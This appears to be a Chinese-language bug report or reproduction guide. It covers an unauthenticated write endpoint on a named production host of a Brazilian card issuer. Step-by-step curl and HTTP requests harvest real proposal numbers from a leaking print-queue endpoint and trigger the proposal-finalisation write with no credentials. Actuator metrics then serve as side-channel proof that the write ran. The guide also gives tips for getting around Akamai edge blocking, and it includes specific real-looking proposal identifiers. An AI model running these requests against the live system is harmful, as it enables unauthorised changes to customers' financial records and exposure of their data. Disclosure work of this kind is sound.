# bcpamat /desmaterializacao/efetivarPropostaDesmat/efetivaProposta 零鉴权写

## 环境与前提
- HOST 示例：https://bcpamat.bradescard.com.br（Akamai 边缘可达，源站直连会 TCP 超时/被挡）
- 该 /desmaterializacao 是与 /vendas 不同的第二个 Spring Boot 应用（APM 服务名分别 efetivarPropostaDesmat 与 efetivaPropostaCartao），所以 actuator 也挂在 /desmaterializacao 前缀下。
- 全程零 Cookie / 零 Authorization / 零 referer；只需一个真实 nrProposta（14 位数字）。
- 必须 `--noproxy '*'`；请求间隔 ≥1.5s。

## 0. 抓真实提案号（只读面，可跳过）
同族只读泄露面先取号，例如打印队列：
```
curl -sk --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"dataInicial":"2026-11-01","dataFinal":"2026-11-14"}' \
  'https://bcpamat.bradescard.com.br/vendas/fila-impressao/buscar'
```
（字段按实际部署调整；返回里取 nrProposta。）

## 1. 负样本：不存在的提案号 → 500
```
POST /desmaterializacao/efetivarPropostaDesmat/efetivaProposta HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"nrProposta":14599999999999}
```
实测：
```
HTTP 500 size=134
{"timestamp":"2026-11-14T03:53:29.189Z","status":500,"error":"Internal Server Error","path":"/efetivarPropostaDesmat/efetivaProposta"}
```
作用：证明后面的 200 不是通用空响应。

## 2. 写前 metrics 基线
```
GET /desmaterializacao/actuator/metrics/http.server.requests?tag=uri:/efetivarPropostaDesmat/efetivaProposta&tag=status:200 HTTP/1.1
Host: <HOST>
```
实测：
```json
{"name":"http.server.requests","measurements":[{"statistic":"COUNT","value":1.0},{"statistic":"TOTAL_TIME","value":0.71222494}],
 "availableTags":[{"tag":"exception","values":["none"]},{"tag":"outcome","values":["SUCCESS"]}, ...]}
```

## 3. 零鉴权触发写
```
POST /desmaterializacao/efetivarPropostaDesmat/efetivaProposta HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"nrProposta":14500212602961}
```
实测：
```
HTTP 200 size=0 time=0.430s
```
字符串形态同样成立：
```
{"nrProposta":"14500212602961"}   → 200/0B 0.453s
{"nrProposta":14500212641801}     → 200/0B 0.455s   （第 2 个真实已公开提案）
```
无 401 / 403 / 重定向登录页。

## 4. 写后 metrics 复核（侧信道取证）
同一 GET，实测：
```json
{"measurements":[{"statistic":"COUNT","value":2.0},
                 {"statistic":"TOTAL_TIME","value":0.764994538},
                 {"statistic":"MAX","value":0.052769598}],
 "availableTags":[{"tag":"exception","values":["none"]},{"tag":"outcome","values":["SUCCESS"]}]}
```
- COUNT 1 → 2（+1）
- TOTAL_TIME 0.764994538 - 0.71222494 = 0.052769598 = 本次请求耗时（与 MAX 同值）
⇒ 本次匿名请求被同 pod 精确计入 status:200/outcome:SUCCESS，排除边缘缓存伪造。

## 5. 副作用观测（诚实界定）
```
GET /vendas/efetivaPropostaCartao/verificaEtapaEfetivacao/145/1/12101/14500212602961
```
实测写后仍：
```json
{"statusEtapa":1,"descricaoEtapa":"Impressao PAC"}
```
与写前基线一致，公开读面观察不到提案阶段推进；且图片/文档读路由与 consultarProposta 常被边缘 403 拦截、无写前 baseline。
⇒ 结论只到「零鉴权写执行成功 + 下游 HTTP 调用返回 OK」，未证实持久化状态变更，定级 medium。

## 失败排查
- 拿到 403 HTML（Akamai Reference ID）⇒ 命中边缘规则，换 UA/降频/稍后重试，或走 --resolve 源站（本环境源站直连超时）。
- 200 但体积很大/是 HTML ⇒ 代理插页或 SPA 兜底，检查是否忘了 --noproxy '*'。
- 全部输入（含不存在号）都 200 ⇒ 网关/CDN 吞了 500，换直连或稍后重试；此时不能断定写成功。
- metrics 里 uri tag 要用完整 `uri:/efetivarPropostaDesmat/efetivaProposta`（不是含前缀的路径），否则 tag 匹配不到返回 404。
- COUNT 不增 ⇒ 可能命中另一 pod（多副本负载均衡），重发 2–3 次再看；或 metrics 端与写端被路由到不同副本。